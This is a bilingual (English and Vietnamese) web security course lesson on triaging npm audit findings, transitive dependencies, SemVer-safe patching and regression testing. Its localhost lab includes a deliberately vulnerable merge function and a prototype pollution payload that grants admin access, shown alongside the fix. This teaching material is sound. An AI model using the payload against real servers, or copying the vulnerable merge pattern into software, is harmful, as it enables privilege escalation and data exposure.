<div class="note-ct"><strong>Lesson from a real student production project:</strong> On a live Next.js + Express + Docker web project, a fix is never finished just because you edited a line or bumped a package version. Just like how every upload, OAuth, and session-revocation patch in that real project required automated tests to prove the exploit failed and normal flows stayed green, every dependency security patch should be paired with a lockfile check and a regression test before deploying.</div>

<p>Run <code>chay/sec-8-1-npm-audit/04-regression-test-after-patch.mjs</code> to see both lockfile verification (<code>lockfileVersion: 3</code> + SHA-512 <code>integrity</code> + <code>dev</code> scope) and an automated <code>node:assert/strict</code> regression test against our local server at <code>127.0.0.1:18582</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Excerpt from chay/sec-8-1-npm-audit/04-regression-test-after-patch.mjs</span>
await fetch('http://127.0.0.1:18582/api/profile/preferences', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: '{"__proto__":{"isAdmin":true}}',
});
const adminRes = await fetch('http://127.0.0.1:18582/api/admin/stats');
assert.equal(adminRes.status, 403);
console.log('PASS: Prototype pollution blocked -&gt; GET /api/admin/stats returned 403');

const prefRes = await fetch('http://127.0.0.1:18582/api/profile/preferences', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ theme: 'dark' }),
});
const prefJson = await prefRes.json();
assert.equal(prefRes.status, 200);
assert.equal(prefJson.theme, 'dark');</code></pre>
<div class="out">=== 1. Lockfile verification (lockfileVersion 3) ===
pkg=mini-merge version=1.2.1 scope=prod status=true
pkg=mini-regex-lint version=2.1.3 scope=dev status=OMITTED_IN_PROD

=== 2. Automated regression tests on 127.0.0.1:18582 ===
PASS: Prototype pollution blocked -&gt; GET /api/admin/stats returned 403
PASS: Normal feature works -&gt; theme updated to "dark"</div>

<h3>What actually works vs. fixes that look safe but are not</h3>
<table>
<thead><tr><th>Incomplete fix many people think is enough</th><th>What actually works</th><th>Why it matters</th></tr></thead>
<tbody>
<tr><td>Running <code>npm audit fix --force</code> right on <code>main</code></td><td>Check <code>isSemVerMajor</code> first; upgrade majors on a dedicated branch after reading CHANGELOG and running tests</td><td><code>--force</code> crosses major boundaries (or downgrades packages) and can break runtime APIs silently</td></tr>
<tr><td>Failing CI on plain <code>npm audit</code> with default settings</td><td>Gate deployment CI with <code>npm audit --omit=dev --audit-level=high</code> and review dev/low issues on a schedule</td><td>Blocking releases over dev-only ReDoS causes teams to bypass security checks completely</td></tr>
<tr><td>Turning off auditing (<code>audit=false</code>) to stop red warnings</td><td>Triage by reachability and record time-boxed exceptions with a ticket when an issue is genuinely unreachable</td><td>Disabling the scanner hides real runtime Critical CVEs when new advisories drop</td></tr>
<tr><td>Editing <code>package.json</code> manually and running <code>npm install</code> in Docker</td><td>Regenerate and commit <code>package-lock.json</code>, then build production images with <code>npm ci --omit=dev</code></td><td><code>npm install</code> in Docker ignores lockfile strictness and can pull untested versions</td></tr>
<tr><td>Assuming updating one parent package fixed the transitive CVE</td><td>Verify with <code>npm ls &lt;pkg&gt;</code> and <code>npm explain &lt;pkg&gt;</code> that no second vulnerable copy remains</td><td>Diamond dependencies can leave an older vulnerable copy nested under another package</td></tr>
</tbody>
</table>

<h3>On the Spring Boot / Java side</h3>
<p>If you also build backend services in <strong>Spring Boot / Java</strong> (see <a href="/courses/spring-boot">the Spring Boot course</a>), the exact same concepts apply under different tool names. Maven (<code>pom.xml</code>) and Gradle (<code>build.gradle</code>) pull huge transitive dependency trees too — that is precisely how Log4Shell (CVE-2021-44228) spread.</p>
<ul>
  <li><strong>Inspecting the tree:</strong> Run <code>mvn dependency:tree</code> (or <code>./gradlew dependencies</code>) — the direct equivalent of <code>npm explain</code> and <code>npm ls</code>.</li>
  <li><strong>Auditing for CVEs:</strong> Use <strong>OWASP Dependency-Check</strong> (<code>mvn org.owasp:dependency-check-maven:check</code>), <strong>Trivy</strong>, or <strong>Snyk</strong> in CI — the equivalent of <code>npm audit</code>.</li>
  <li><strong>Overriding a vulnerable transitive version:</strong> In Spring Boot Maven projects, either override the Spring Boot BOM property inside <code>&lt;properties&gt;</code> or pin the exact artifact inside <code>&lt;dependencyManagement&gt;</code> — the exact equivalent of npm's <code>"overrides"</code>.</li>
</ul>
<p>Quick XML syntax note: <code>&lt;dependencyManagement&gt;</code> does <em>not</em> add a library directly to your app; it only says "if any dependency anywhere in the tree pulls in this groupId + artifactId, force it to use this patched version." (This <code>pom.xml</code> snippet is illustrative for Spring Boot / Maven and is not executed in this lesson's Node environment; it achieves the same transitive pin as Demo 3 above.)</p>
<pre><code class="language-html">&lt;!-- Equivalent to npm "overrides" in a Spring Boot pom.xml --&gt;
&lt;properties&gt;
  &lt;!-- Override a version managed by spring-boot-starter-parent BOM --&gt;
  &lt;log4j2.version&gt;2.24.3&lt;/log4j2.version&gt;
&lt;/properties&gt;

&lt;dependencyManagement&gt;
  &lt;dependencies&gt;
    &lt;dependency&gt;
      &lt;groupId&gt;com.fasterxml.jackson.core&lt;/groupId&gt;
      &lt;artifactId&gt;jackson-databind&lt;/artifactId&gt;
      &lt;version&gt;2.18.2&lt;/version&gt;
    &lt;/dependency&gt;
  &lt;/dependencies&gt;
&lt;/dependencyManagement&gt;</code></pre>

<h3>Advanced nuances and industry scanning tools</h3>
<p>Once you master basic <code>npm audit</code> triage, four real-world nuances separate junior guesses from senior security judgement:</p>
<ul>
  <li><strong>Diamond dependencies (multiple copies of one package):</strong> Suppose <code>pkg-a</code> depends on <code>mini-merge@^1.0.0</code> and <code>pkg-b</code> depends on <code>mini-merge@^2.0.0</code>. npm installs <em>both</em> versions (one hoisted at the top of <code>node_modules</code>, one nested inside <code>node_modules/pkg-b/node_modules/mini-merge</code>). Updating only one parent leaves the other copy vulnerable — always confirm with <code>npm ls &lt;pkg&gt;</code>.</li>
  <li><strong>CVSS is not the whole story — EPSS and CISA KEV:</strong> CVSS measures theoretical severity if exploited, not whether attackers are actively exploiting it today. Security teams combine CVSS with <strong>EPSS (Exploit Prediction Scoring System)</strong> — which estimates the probability of exploitation in the wild — and the <strong>CISA KEV (Known Exploited Vulnerabilities)</strong> catalog, which lists CVEs already confirmed to be actively exploited. A CVSS 7.5 vulnerability on CISA KEV in a public API is far more urgent than a CVSS 9.8 vulnerability with no known exploit sitting in an unused code path.</li>
  <li><strong>VEX (Vulnerability Exploitability eXchange):</strong> A machine-readable statement teams attach to a release explaining <em>why</em> a specific CVE present in the dependency list is "not affected" (for example, vulnerable function never invoked), replacing messy ad-hoc spreadsheets.</li>
  <li><strong>Other scanners you will see at companies:</strong> Besides <code>npm audit</code> (and <code>pnpm audit</code> / <code>yarn npm audit</code>), teams run <strong>OSV-Scanner</strong> (Google's open-source scanner backed by osv.dev), <strong>Trivy</strong> (scans both lockfiles and Docker OS packages), <strong>Snyk</strong>, and <strong>OWASP Dependency-Check</strong>. In <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3 — Dependabot, Renovate and SBOM</a> you will automate update pull requests and generate an SBOM; in <a href="/courses/web-security/learn?lessonSlug=sec-8-4-it-phu-thuoc">Lesson 8.4 — Fewer dependencies, fewer problems</a> you will learn how to evaluate a library before installing it in the first place.</li>
</ul>

<h3>How engineering teams handle this at work</h3>
<p>On an internship (OJT) or backend team running Node.js + Docker + GitHub Actions (see also <a href="/courses/devsecops">DevSecOps</a>, <a href="/courses/github-actions">GitHub Actions</a>, <a href="/courses/docker">Docker</a>, and <a href="/courses/nodejs">Node.js</a>), dependency auditing follows a disciplined loop:</p>
<ol>
  <li><strong>Two-tier CI gates:</strong> Every pull request runs <code>npm audit --omit=dev --audit-level=high</code> so no new High/Critical runtime vulnerability slips into production. A scheduled weekly job runs full <code>npm audit</code> (including <code>devDependencies</code> and Moderate/Low findings) so technical debt never piles up.</li>
  <li><strong>Structured triage before patching:</strong> When a scan fails, the engineer runs <code>npm explain &lt;pkg&gt;</code>, opens the GHSA/CVE page, checks reachability in the codebase, and checks whether <code>fixAvailable</code> requires a major bump.</li>
  <li><strong>Safe patch PR + verification:</strong> Patch/minor fixes or scoped <code>overrides</code> go in a clean PR with updated <code>package-lock.json</code> and passing unit/integration tests. Major bumps get their own PR with migration notes.</li>
  <li><strong>Time-boxed exceptions, never silent ignores:</strong> If a CVE has no upstream patch yet and is confirmed unreachable in production, the team logs a tracking ticket with an expiry date (for example 30 days) and revisits it when a patch drops.</li>
</ol>

<h3>What interviewers will ask</h3>
<ul>
  <li><strong>Q1: "You run <code>npm audit</code> on our repo and see 30 High warnings. Do you run <code>npm audit fix --force</code>?"</strong><br><strong>Short answer:</strong> No. First I run <code>npm audit --omit=dev</code> to separate production runtime packages from <code>devDependencies</code>, then trace each remaining package with <code>npm explain</code> and read the GHSA/CWE to check reachability. For non-breaking patches I use <code>npm audit fix</code> or targeted updates; for <code>isSemVerMajor: true</code> upgrades I create a separate branch, review breaking changes, update call sites, and run the test suite because <code>--force</code> can break APIs or even downgrade packages.</li>
  <li><strong>Q2: "A transitive dependency has a High CVE, but the direct parent library has not released an update yet. How do you patch it?"</strong><br><strong>Short answer:</strong> First verify whether the vulnerable code path is reachable. If it is, in npm 8.3+ I pin a compatible patched patch/minor version using <code>"overrides"</code> in <code>package.json</code> (or <code>&lt;dependencyManagement&gt;</code> / <code>&lt;properties&gt;</code> in Maven for Spring Boot), verify with <code>npm ls &lt;pkg&gt;</code> that no vulnerable copy remains, run regression tests, and open a reminder to remove the override once the parent package updates.</li>
  <li><strong>Q3: "Why should a Dockerfile and CI pipeline use <code>npm ci --omit=dev</code> instead of <code>npm install</code>?"</strong><br><strong>Short answer:</strong> <code>npm ci</code> installs the exact resolved tree locked in <code>package-lock.json</code>, verifies SHA-512 integrity hashes, and fails fast if the lockfile is out of sync — preventing unexpected version drift between local tests and production. Adding <code>--omit=dev</code> keeps linters, test frameworks, and their CVEs out of the production container image.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li>Run <code>node chay/sec-8-1-npm-audit/01-vuln-transitive-demo.mjs</code> on your machine. Watch line 3 flip from <code>200</code> (admin leak under <code>miniMerge_1_2_0</code>) to <code>403</code> (blocked under <code>miniMerge_1_2_1</code>). Now run a two-step experiment on <code>miniMerge_1_2_1</code>: first, remove <em>only</em> <code>'__proto__'</code> from <code>BLOCKED_KEYS</code> and re-run — notice line 3 <em>still</em> stays <code>403</code> because <code>Object.hasOwn(target, key)</code> is a second barrier (<code>target['__proto__'] = {}</code> only swaps <code>target</code>'s own prototype instead of polluting <code>Object.prototype</code>). Second, also replace <code>!Object.hasOwn(target, key) || typeof target[key] !== 'object'</code> with <code>!target[key]</code> (or switch the second <code>runScenario</code> call to <code>miniMerge_1_2_0</code>) and re-run — now line 3 flips from <code>403</code> back to <code>200</code>. Restore <code>miniMerge_1_2_1</code> afterwards.</li>
  <li>Open <code>chay/sec-8-1-npm-audit/02-triage-audit-json.mjs</code>. In <code>projectContext</code>, change <code>'mini-xml-helper'</code> from <code>reachable: false</code> to <code>reachable: true</code>; then in <code>auditReport.vulnerabilities['mini-xml-helper']</code>, change <code>severity</code> from <code>'moderate'</code> to <code>'high'</code> (since <code>triage()</code> reads <code>entry.severity</code>). Re-run the script and observe how <code>prod_reachable</code> increases from <code>2</code> to <code>3</code> and its priority jumps from <code>P1</code> to <code>P0</code>. Restore the file afterwards.</li>
  <li>Run <code>node chay/sec-8-1-npm-audit/03-semver-and-force-trap.mjs</code> and <code>node chay/sec-8-1-npm-audit/04-regression-test-after-patch.mjs</code>. In <code>03-semver-and-force-trap.mjs</code>, note that <code>renderPostWith(lib, raw)</code> is shared by both v2 and v3 — if you unconditionally changed it to <code>lib.render({ source: raw })</code>, the v2 line would silently print <code>&lt;p&gt;[object Object]&lt;/p&gt;</code>. Instead, add a parameter or branch such as <code>function renderPostWith(lib, raw, wrap = false) { return lib.render(wrap ? { source: raw } : raw); }</code>, pass <code>true</code> only for <code>miniMarkdownV3</code> (and log its return value inside <code>try</code>) — mimicking a planned major-version migration PR — then confirm the <code>TypeError</code> crash disappears while the v2 line still prints <code>&lt;p&gt;Hello FPTU&lt;/p&gt;</code>. Restore the file afterwards.</li>
  <li>On any real Node.js project on your laptop (with internet access), run <code>npm audit --omit=dev</code>. Pick one reported package and run <code>npm explain &lt;package-name&gt;</code> to trace which direct dependency pulled it in.</li>
</ol>
<p><strong>Done when:</strong> All four scripts in <code>chay/sec-8-1-npm-audit/</code> run cleanly with exit code 0, <code>04-regression-test-after-patch.mjs</code> prints both <code>PASS:</code> lines, and you can trace at least one transitive package in your own project with <code>npm explain</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Transitive dependency</span><span class="v">A library installed indirectly because one of your direct dependencies depends on it.</span></div>
<div class="kv"><span class="k">Security advisory</span><span class="v">A formal notice describing a vulnerability, affected version range, severity, and patched version.</span></div>
<div class="kv"><span class="k">CVE / GHSA</span><span class="v">Standard unique IDs for disclosed vulnerabilities (global CVE ID and GitHub Security Advisory ID).</span></div>
<div class="kv"><span class="k">CVSS</span><span class="v">A 0.0–10.0 scoring scale rating theoretical vulnerability severity (Low, Moderate, High, Critical).</span></div>
<div class="kv"><span class="k">Reachability</span><span class="v">Whether a vulnerable function in a dependency is actually shipped to production and reachable by untrusted input.</span></div>
<div class="kv"><span class="k">SemVer</span><span class="v">Semantic Versioning (<code>MAJOR.MINOR.PATCH</code>) signaling whether an upgrade is backwards-compatible or breaking.</span></div>
<div class="kv"><span class="k">Lockfile (<code>package-lock.json</code>)</span><span class="v">The file that pins exact resolved versions and SHA-512 integrity hashes for reproducible installs with <code>npm ci</code>.</span></div>
<div class="kv"><span class="k"><code>overrides</code> / <code>dependencyManagement</code></span><span class="v">Config mechanism in npm / Maven to force a patched version of a transitive dependency before its parent updates.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Your app runs hundreds of transitive packages you did not write — supply chain vulnerabilities sit under <strong>A03:2025 Software Supply Chain Failures</strong> (formerly A06:2021).</li>
  <li>Read every advisory's <strong>GHSA/CVE</strong>, <strong>CWE</strong>, <strong>CVSS</strong>, and <code>fixAvailable</code> field instead of reacting only to the red count.</li>
  <li>Always check <strong>reachability</strong> first: separate runtime packages from <code>devDependencies</code> with <code>npm audit --omit=dev</code> and trace dependency paths with <code>npm explain</code>.</li>
  <li>Never run <code>npm audit fix --force</code> blindly — it crosses SemVer <code>MAJOR</code> boundaries and can break APIs; handle major bumps in a dedicated branch with tests.</li>
  <li>When a transitive dependency is stuck behind an un-updated parent, pin a compatible patch via <code>"overrides"</code> (or Maven <code>&lt;dependencyManagement&gt;</code> in Spring Boot).</li>
  <li>Commit <code>package-lock.json</code>, build production images with <code>npm ci --omit=dev</code>, and verify every security upgrade with automated regression tests.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Official OWASP Top 10 (2025) overview, including A03:2025 Software Supply Chain Failures.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Practical guidance on inventorying dependencies, triaging advisories, and upgrading safely across ecosystems.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/auditing-package-dependencies-for-security-vulnerabilities" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">npm Docs — Auditing package dependencies</span><span class="lc-sub">Official reference for <code>npm audit</code>, audit flags, exit codes, and remediation workflows.</span></span>
</a>
<a class="link-card" href="https://semver.org/" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">Semantic Versioning 2.0.0 Specification</span><span class="lc-sub">The exact rules behind MAJOR.MINOR.PATCH so you never confuse a safe patch with a breaking upgrade.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 8.2 — Malicious packages and typosquatting</span><span class="lc-sub">What happens when an attacker publishes a deliberately poisoned package instead of exploiting an accidental bug.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 8 · Bài 8.1 · Chuỗi cung ứng &amp; thư viện phụ thuộc</span>
<h2>Đừng hoảng khi npm audit báo 47 lỗ hổng — hãy phân loại mức độ, kiểm xem có thật sự ảnh hưởng, rồi vá mà không làm gãy ứng dụng</h2>
<p class="lead">Bạn vừa gõ <code>npm install</code> cho đồ án nhóm thì màn hình terminal đỏ rực: <em>"47 vulnerabilities (3 low, 18 moderate, 22 high, 4 critical) — To address all issues, run: npm audit fix --force."</em> Nếu làm theo câu gợi ý đó một cách mù quáng, app có thể gãy tan tành ngay đêm trước buổi bảo vệ. Ngược lại, nếu phớt lờ mọi cảnh báo, bạn có thể đẩy một lỗ hổng bị khai thác thật lên server production. Bài này cho bạn quy trình điềm tĩnh như kỹ sư đi làm: đọc đúng một cảnh báo bảo mật (CVE, GHSA, CWE, CVSS), kiểm tra xem lỗ hổng có thật sự chạm tới code đang chạy hay không, và cập nhật an toàn bằng SemVer, <code>overrides</code>, <code>npm ci</code> cùng test hồi quy. Trong <strong>OWASP Top 10:2025</strong>, chủ đề này thuộc <strong>A03:2025 — Software Supply Chain Failures</strong> (lỗi chuỗi cung ứng phần mềm, mở rộng từ <strong>A06:2021 — Vulnerable and Outdated Components</strong>).</p>

<h3>Vì sao code của bạn sạch mà app vẫn có lỗ hổng?</h3>
<p>Hãy hình dung ứng dụng Node.js của bạn như một bếp nhà hàng. Bạn tự nấu món chính (các route API, nghiệp vụ, câu truy vấn Prisma), nhưng bạn không tự trồng ớt hay tự xay bột mì. Bạn mua nước chấm và gia vị từ mười lăm nhà cung cấp (<strong>direct dependencies</strong> — thư viện phụ thuộc trực tiếp trong <code>package.json</code>), và mỗi nhà cung cấp đó lại mua nguyên liệu thô từ hàng chục nhà cung cấp phụ mà bạn chưa từng nghe tên (<strong>transitive dependencies</strong> — phụ thuộc bắc cầu nằm sâu trong <code>node_modules</code>). Nếu một nhà cung cấp phụ giao lô bột ớt nhiễm bẩn, mọi món ăn dùng chai nước chấm đó đều dính — dù bếp của bạn lau chùi sạch bóng.</p>
<p>Một đồ án sinh viên SWP391 dùng Express, Prisma, Next.js và ESLint chỉ ghi khoảng một chục dòng trong <code>package.json</code>, nhưng thư mục <code>node_modules</code> nở ra hàng trăm gói con. Phần lớn lượng code đang chạy trong tiến trình Node trên VPS của bạn không phải do bạn viết.</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Code bạn tự viết</span><span class="lz-v">Route, controller, truy vấn Prisma, trang React mà nhóm bạn tự viết và review trong pull request.</span></div>
<div class="lz-layer"><span class="lz-k">Direct dependencies</span><span class="lz-v">Các thư viện khai báo thẳng trong <code>package.json</code> (ví dụ <code>express</code>, <code>next</code>, <code>mini-config-loader</code>).</span></div>
<div class="lz-layer"><span class="lz-k">Transitive dependencies</span><span class="lz-v">Thư viện bắc cầu bị kéo theo bởi gói trực tiếp, nhiều khi sâu 2–3 tầng (ví dụ <code>mini-config-loader</code> -&gt; <code>mini-merge</code>). Phần lớn cảnh báo bất ngờ ẩn ở đây.</span></div>
<div class="lz-layer"><span class="lz-k">Lockfile &amp; Registry</span><span class="lz-v"><code>package-lock.json</code> ghi cứng phiên bản chính xác và mã băm toàn vẹn SHA-512 của từng gói tải về từ kho npm registry.</span></div>
</div>

<p>Kẻ tấn công rất thích lỗ hổng nằm trong thư viện đã công bố vì chúng không cần mất công tìm lỗ hổng mới trong code riêng của bạn — chỉ cần quét khắp internet tìm máy chủ nào chưa cập nhật bản vá. Ba lỗ hổng và sự cố có thật, được ghi nhận rộng rãi — ở cả hệ sinh thái Java lẫn npm — cho thấy cái giá của việc bỏ quên thư viện phụ thuộc:</p>
<ul>
  <li><strong>Equifax (2017) — CVE-2017-5638 (Apache Struts 2):</strong> Một lỗ hổng thực thi mã từ xa nghiêm trọng trong Apache Struts 2 đã được công bố và có bản vá từ tháng 3/2017. Equifax không rà ra và không vá kịp một cổng web công khai đang dùng phiên bản Struts dính lỗi. Vài tháng sau, kẻ tấn công khai thác đúng lỗ hổng đã biết đó, làm lộ dữ liệu cá nhân của khoảng 147 triệu người (ghi nhận trong báo cáo của GAO và FTC Hoa Kỳ). Bản vá đã có sẵn nhiều tháng trước khi vụ tấn công xảy ra.</li>
  <li><strong>Log4Shell (2021) — CVE-2021-44228 (Apache Log4j 2):</strong> Lỗ hổng thực thi mã từ xa đạt điểm tối đa CVSS 10.0 nằm trong <code>log4j-core</code>, một thư viện ghi log Java. Điều khiến cả ngành giật mình là rất nhiều đội kỹ sư khẳng định "hệ thống bên mình không dùng Log4j" — cho tới khi họ rà cây phụ thuộc bắc cầu và phát hiện nó bị kéo vào tự động qua các framework và SDK khác.</li>
  <li><strong>lodash <code>defaultsDeep</code> (2019) — CVE-2019-10744 (<code>GHSA-jf85-cpcp-j695</code>, npm / JavaScript):</strong> Lỗ hổng Prototype Pollution (<code>CWE-1321</code>) đạt mức <strong>CVSS 9.1 (Critical)</strong> trong <code>lodash &lt; 4.17.12</code> (nối tiếp lỗi prototype pollution trước đó trong hàm <code>merge</code>/<code>defaultsDeep</code> là <code>CVE-2018-3721</code>, đều được ghi nhận trên NVD và GitHub Advisory Database). Vì <code>lodash</code> là gói bắc cầu bị kéo vào qua hàng nghìn gói npm khác, một payload có dạng <code>constructor.prototype</code> có thể làm nhiễm bẩn <code>Object.prototype</code> trong vô số ứng dụng Node.js dù lập trình viên không hề import trực tiếp <code>lodash</code>.</li>
</ul>
<p>Bài này tập trung vào thư viện mã nguồn mở hợp pháp nhưng có lỗ hổng vô tình đã công bố. Trường hợp kẻ xấu cố tình tung gói độc hoặc giả tên (typosquatting, mã độc chạy trong <code>postinstall</code>) sẽ học kỹ ở <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Bài 8.2 — Gói độc và giả tên</a>.</p>

<h3>Thấy tận mắt: lỗ hổng nằm ở thư viện bắc cầu, bị khai thác và được vá</h3>
<div class="callout warn"><strong>Nguyên tắc đạo đức — chỉ chạy trong phòng lab cục bộ:</strong> Mọi ví dụ khai thác trong bài chỉ chạy trên server HTTP thử nghiệm của chính bạn tại <code>127.0.0.1</code> (cổng 18581–18582) và tắt ngay sau khi chạy xong. Tuyệt đối không thử nghiệm lỗ hổng trên website, API hay máy chủ của người khác khi chưa được phép bằng văn bản.</div>
<p>Giả sử backend của bạn có route <code>POST /api/profile/preferences</code> cho sinh viên đăng nhập lưu tuỳ chọn giao diện (chế độ tối, ngôn ngữ). Route của bạn gọi một thư viện trực tiếp là <code>mini-config-loader</code>, còn bên trong thư viện đó lại gọi một hàm tiện ích bắc cầu là <code>mini-merge@1.2.0</code>. Giống hệt lỗi <strong>Prototype Pollution</strong> (ô nhiễm nguyên mẫu) mà bạn đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Bài 6.3</a>, bản <code>mini-merge@1.2.0</code> sao chép đệ quy các khoá của object mà không chặn khoá đặc biệt <code>__proto__</code>.</p>
<p>Ở bản vá <code>mini-merge@1.2.1</code>, thư viện kết hợp hai lớp chặn: từ chối các khoá nguy hiểm qua <code>BLOCKED_KEYS</code> và kiểm tra bằng <code>Object.hasOwn(target, key)</code>. Giải thích nhanh cú pháp <code>Object.hasOwn()</code> (có từ ES2022 / Node 16.9+): khác với <code>if (target[key])</code> vốn đi lần ngược lên chuỗi prototype, lệnh <code>Object.hasOwn(obj, 'theme')</code> chỉ trả về <code>true</code> khi <code>'theme'</code> là thuộc tính nằm trực tiếp trên chính <code>obj</code>, bỏ qua mọi thuộc tính kế thừa. Lưu ý vì sao chính <code>Object.hasOwn(target, key)</code> cũng là một lớp chặn thứ hai chống ô nhiễm <code>Object.prototype</code>: ngay cả khi thiếu <code>'__proto__'</code> trong <code>BLOCKED_KEYS</code>, <code>Object.hasOwn(target, '__proto__')</code> vẫn trả về <code>false</code>, nên dòng <code>target['__proto__'] = {}</code> chạy trước — chỉ đổi prototype của riêng <code>target</code> sang một object rỗng mới, rồi gán <code>isAdmin</code> vào object mới đó mà không chạm tới <code>Object.prototype</code> dùng chung. Cũng chính phép kiểm <code>hasOwn</code> này vô hiệu hoá payload <code>{"constructor":{"prototype":{"isAdmin":true}}}</code> ở bản 1.2.1: <code>Object.hasOwn(target, 'constructor')</code> trả về <code>false</code>, nên mã tạo một thuộc tính riêng mới <code>target.constructor = {}</code> rồi gán tiếp vào đó, không bao giờ chạm tới <code>Object.prototype</code> (đường <code>constructor.prototype</code> chỉ gây nhiễm ở bản 1.2.0, nơi <code>target[key]</code> lần theo hàm dựng <code>Object</code> được kế thừa). Vì vậy hãy giữ <code>BLOCKED_KEYS</code> như một lớp <strong>phòng thủ chiều sâu</strong>, chứ không phải thứ duy nhất ngăn ô nhiễm: nó chặn việc đổi prototype của riêng <code>target</code> (thiếu nó, <code>target</code> sẽ kế thừa <code>isAdmin: true</code> từ prototype mới, nên một phép kiểm sau này kiểu <code>if (prefs.isAdmin)</code> trên chính object đã merge vẫn bị lừa), chặn việc ghi đè <code>target.constructor</code>, và không phụ thuộc vào một điều kiện <code>hasOwn</code> duy nhất mà lần refactor sau có thể vô tình làm hỏng.</p>
<p>Bạn có thể chạy thẳng tệp độc lập <code>chay/sec-8-1-npm-audit/01-vuln-transitive-demo.mjs</code> trên máy mình (Node 22+, không cần cài thêm gói nào). Dưới đây là phần lõi thư viện bản lỗi so với bản vá và kịch bản thử trên <code>127.0.0.1:18581</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Trích từ chay/sec-8-1-npm-audit/01-vuln-transitive-demo.mjs</span>
<span class="tok-comment">// Thư viện bắc cầu mini-merge@1.2.0 (CÓ LỖ): cho phép ô nhiễm __proto__</span>
function miniMerge_1_2_0(target, source) {
  for (const key of Object.keys(source)) {
    if (source[key] &amp;&amp; typeof source[key] === 'object' &amp;&amp; !Array.isArray(source[key])) {
      if (!target[key]) target[key] = {};
      miniMerge_1_2_0(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

<span class="tok-comment">// Thư viện bắc cầu mini-merge@1.2.1 (ĐÃ VÁ): chặn các khoá chạm prototype</span>
const BLOCKED_KEYS = new Set(['__proto__', 'constructor', 'prototype']);
function miniMerge_1_2_1(target, source) {
  for (const key of Object.keys(source)) {
    if (BLOCKED_KEYS.has(key)) continue;
    if (source[key] &amp;&amp; typeof source[key] === 'object' &amp;&amp; !Array.isArray(source[key])) {
      if (!Object.hasOwn(target, key) || typeof target[key] !== 'object') {
        target[key] = {};
      }
      miniMerge_1_2_1(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

<span class="tok-comment">// Route admin kiểm currentUser.isAdmin (sinh viên không có thuộc tính isAdmin)</span>
<span class="tok-comment">// Kẻ tấn công gửi: POST http://127.0.0.1:18581/api/profile/preferences</span>
<span class="tok-comment">// Body: '{"__proto__": {"isAdmin": true}}'</span></code></pre>
<div class="out">=== BEFORE PATCH (mini-merge@1.2.0) ===
1) GET /api/admin/stats (before attack): 403 {"error":"FORBIDDEN","role":"student"}
2) POST /api/profile/preferences (payload): 200 {"ok":true,"preferences":{"theme":"light","lang":"vi"}}
3) GET /api/admin/stats (after attack):  200 {"secretMetrics":{"activeUsers":1420,"revenue":"CONFIDENTIAL"}}
4) POST /api/profile/preferences (normal):  200 {"ok":true,"preferences":{"theme":"dark","lang":"vi"}}
=== AFTER PATCH (mini-merge@1.2.1) ===
1) GET /api/admin/stats (before attack): 403 {"error":"FORBIDDEN","role":"student"}
2) POST /api/profile/preferences (payload): 200 {"ok":true,"preferences":{"theme":"light","lang":"vi"}}
3) GET /api/admin/stats (after attack):  403 {"error":"FORBIDDEN","role":"student"}
4) POST /api/profile/preferences (normal):  200 {"ok":true,"preferences":{"theme":"dark","lang":"vi"}}</div>
<p>Hãy đọc kỹ dòng 1 tới dòng 3 ở phần <code>BEFORE PATCH</code>. Code route của bạn không hề đụng tới <code>Object.prototype</code>. Vậy mà chỉ một request JSON gửi vào route đổi giao diện tưởng chừng vô hại đã làm nhiễm bẩn <code>Object.prototype.isAdmin = true</code> thông qua một gói bắc cầu nằm sâu hai tầng, khiến <code>GET /api/admin/stats</code> lật từ <code>403 FORBIDDEN</code> thành <code>200</code> và lộ toàn bộ số liệu mật. Sau khi nâng <code>mini-merge</code> từ <code>1.2.0</code> lên <code>1.2.1</code> (chỉ một bản vá patch nhỏ), đúng payload tấn công đó bị chặn lại ở <code>403</code>, còn chức năng đổi <code>theme: "dark"</code> bình thường vẫn chạy <code>200</code> như cũ.</p>
